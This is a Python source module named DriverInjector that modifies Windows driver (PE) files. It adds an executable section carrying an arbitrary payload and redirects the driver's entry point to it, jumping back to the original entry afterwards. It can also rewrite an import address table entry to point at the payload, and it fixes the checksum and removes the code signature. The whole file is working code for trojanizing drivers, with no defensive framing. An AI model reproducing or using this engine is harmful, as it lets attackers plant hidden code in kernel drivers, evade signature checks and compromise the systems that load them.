"""
DriverInjector — PE section injection and import hook engine for Windows driver files.
"""

import struct, hashlib, copy
from typing import Dict, Any

from .pe_constants import (
    IMAGE_SCN_CNT_CODE, IMAGE_SCN_MEM_EXECUTE,
    IMAGE_SCN_MEM_READ, IMAGE_SCN_MEM_WRITE,
)
from .pefile import PEFile


class DriverInjector:
    def __init__(self, pe: PEFile):
        self.pe = pe
        self.payload_offset = 0
        self.payload_rva = 0
        self.payload_size = 0
        self.injection_method = ""
        self.original_entry = pe.entry_point
        self.backup_data = copy.deepcopy(pe.data)

    def inject_payload_section(self, payload: bytes) -> bool:
        char = IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE | IMAGE_SCN_MEM_READ
        if len(payload) > 0x1000:
            char |= IMAGE_SCN_MEM_WRITE
        name = f'.bf{hashlib.md5(payload[:16]).hexdigest()[:4]}'
        sec = self.pe.add_section(name, len(payload), char)
        raw_ptr = sec['raw_ptr']
        for i, b in enumerate(payload):
            idx = raw_ptr + i
            if idx < len(self.pe.data):
                self.pe.data[idx] = b
        self.payload_offset = raw_ptr
        self.payload_rva = sec['virtual_address']
        self.payload_size = len(payload)
        return True

    def hook_entry_point(self) -> bool:
        if self.payload_rva == 0:
            return False
        stub_rva = self.payload_rva + self.payload_size
        if self.pe.is_pe64:
            stub = b'\xFF\x25\x00\x00\x00\x00'
            stub += struct.pack('<Q', self.pe.image_base + self.original_entry)
        else:
            rel32 = self.original_entry - (stub_rva + 5)
            stub = b'\xE9' + struct.pack('<i', rel32)
        stub_off = self.pe.rva_to_offset(stub_rva)
        if stub_off < 0:
            return False
        sec = self.pe.sections[-1]
        total_vsize = self.payload_size + len(stub)
        sec['virtual_size'] = total_vsize
        sec_off = self.pe.section_table_off + sec['index'] * 40 + 8
        self.pe._write_dword(sec_off, total_vsize)
        for i, b in enumerate(stub):
            idx = stub_off + i
            if idx < len(self.pe.data):
                self.pe.data[idx] = b
        self.pe._write_dword(self.pe.optional_header_off + 0x10, self.payload_rva)
        self.injection_method = 'entry_point'
        return True

    def hook_import(self, dll_pattern: str, func_pattern: str = "") -> bool:
        if self.payload_rva == 0:
            return False
        target = None
        for imp in self.pe.imports:
            if dll_pattern.lower() in imp['dll_name'].lower():
                for f in imp['functions']:
                    fname = f.get('name', '')
                    if func_pattern.lower() in fname.lower():
                        target = (imp, f)
                        break
        if target is None:
            return False
        imp, func = target
        iat_offset = self.pe.rva_to_offset(imp['iat_rva'])
        if iat_offset < 0:
            return False
        new_addr = self.pe.image_base + self.payload_rva
        entry_size = 8 if self.pe.is_pe64 else 4
        iat_pos = iat_offset
        int_pos = self.pe.rva_to_offset(imp['lookup_rva'])
        if int_pos < 0:
            return False
        while iat_pos + entry_size <= self.pe.size and int_pos + entry_size <= self.pe.size:
            if self.pe.is_pe64:
                iat_val = self.pe._read_qword(iat_pos)
                int_val = self.pe._read_qword(int_pos)
            else:
                iat_val = self.pe._read_dword(iat_pos)
                int_val = self.pe._read_dword(int_pos)
            if iat_val == 0:
                break
            if int_val == func['value']:
                if self.pe.is_pe64:
                    self.pe._write_qword(iat_pos, new_addr)
                else:
                    self.pe._write_dword(iat_pos, new_addr & 0xFFFFFFFF)
                self.injection_method = 'iat_hook'
                return True
            iat_pos += entry_size
            int_pos += entry_size
        return False

    def fix_checksum(self):
        return self.pe.fix_checksum()

    def handle_signature(self):
        if self.pe.has_signature:
            self.pe.remove_signature()

    def verify(self) -> bool:
        ep = self.pe.entry_point
        for s in self.pe.sections:
            if s['virtual_address'] <= ep < s['virtual_address'] + s['virtual_size']:
                return True
        return False

    def restore(self):
        self.pe.data = copy.deepcopy(self.backup_data)
